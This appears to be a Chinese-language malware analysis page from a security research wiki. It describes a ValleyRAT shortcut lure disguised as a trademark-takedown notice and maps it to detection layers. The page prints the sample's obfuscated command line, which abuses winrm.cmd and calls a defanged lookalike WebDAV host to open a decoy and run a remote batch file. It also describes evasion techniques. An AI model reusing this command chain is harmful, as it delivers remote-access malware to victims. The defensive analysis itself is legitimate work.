---
title: "Windows 2026-12 银狐 ValleyRAT 商标侵权恐吓 LNK trademark misuse remova.lnk（滥用 winrm.cmd LOLBin + @SSL WebDAV 实样）"
type: sample-analysis
track: "高危权限诱导"
platform: "Windows"
family: "ValleyRAT-WinRM-WebDAV-LNK"
sha256: "0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f"
first_seen: "2026-12-05"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\0d0a60d6d29129db\0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.lnk"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.zip"
parent_page: "[APT] Blind Eagle滥用Windows库配置文件挂载远程WebDAV目录诱导资源管理器双击木马案.md"
attack_surface: ["Windows-LNK-WinRM-LOLBin", "Windows-SSL-WebDAV-RemoteExec"]
coercion_mechanisms: ["trademark-misuse-legal-removal-fear"]
evasion_techniques: ["system32-winrm-cmd-lolbin-proxy", "caret-obfuscated-start-command", "at-ssl-webdav-lookalike-windowss-help"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
---

# Windows 2026-12 银狐 ValleyRAT 商标侵权恐吓 LNK trademark misuse remova.lnk（滥用 winrm.cmd LOLBin + @SSL WebDAV 实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f` |
| **归档 SHA-256（MalwareBazaar）** | `0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f` |
| **原始文件名 / 类型** | `trademark misuse remova.lnk` / `lnk`（`2,005` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `Windows` / `ValleyRAT-WinRM-WebDAV-LNK` |
| **首次捕获日期 / 情报标签** | `2026-12-05` / `lnk, ValleyRAT` |
| **本地解包实样路径** | [0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/0d0a60d6d29129db/0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\0d0a60d6d29129db\0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.lnk`) |
| **本地原始加密归档路径** | [0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.zip`) |
| **挂载父页面** | [[[APT] Blind Eagle滥用Windows库配置文件挂载远程WebDAV目录诱导资源管理器双击木马案]] |

## 2. 实样深度逆向摘要

2026-12-05 实时捕获的国内及跨境高频远控 **`ValleyRAT`（银狐系）** 法律恐吓快捷方式 **`trademark misuse remova.lnk`**（2,005 字节）。样本巧妙绕过对 `cmd.exe`/`powershell.exe` 的直接监控，改为调用微软系统内置远程管理批处理脚本 **`C:\Windows\System32\winrm.cmd`** 作为 LOLBin 代理，并借命令分隔符 `&` 与脱字符 `^` 拼接 **`&star^t \\lai[.]windowss[.]help@SSL\webdav\1[.]txt &call \\lai[.]windowss[.]help@SSL\webdav\49yyy[.]cmd`**，在仿冒微软域名 `windowss[.]help` 上经加密 WebDAV（`@SSL`）前台弹假文本文档掩护、后台直接执行远端批处理投放 `ValleyRAT`！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`lnk` / `2,005` 字节
- 冷门 `winrm.cmd` LOLBin + 加密 WebDAV 双轨命令铁证：LNK 参数直接调用 `Windows\System32\winrm[.]cmd` 并附带 `&star^t \\lai[.]windowss[.]help@SSL\webdav\1[.]txt &call ...\49yyy[.]cmd`。
- 高度拟真法务恐吓主题：“商标侵权下架通知”专门针对电商、品牌运营与企业客服人员。

## 4. 真实诱导与攻击链还原

以“商标侵权投诉/下架通知”投递 `.lnk` -> 双击通过 `winrm.cmd` 经 `@SSL` WebDAV 打开远端掩护文本 `1.txt` 麻痹受害者 -> 同步 `call` 远端 `49yyy.cmd` 落地驻留 `ValleyRAT` 远控窃密。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 `.lnk` 指向 `winrm.cmd` 并携带 `@SSL\webdav\` 与脱字符 `star^t` 零误报静态判黑；`HSDR` 在 `winrm.cmd` 派生远程 WebDAV `.cmd` 执行时秒级拦截。
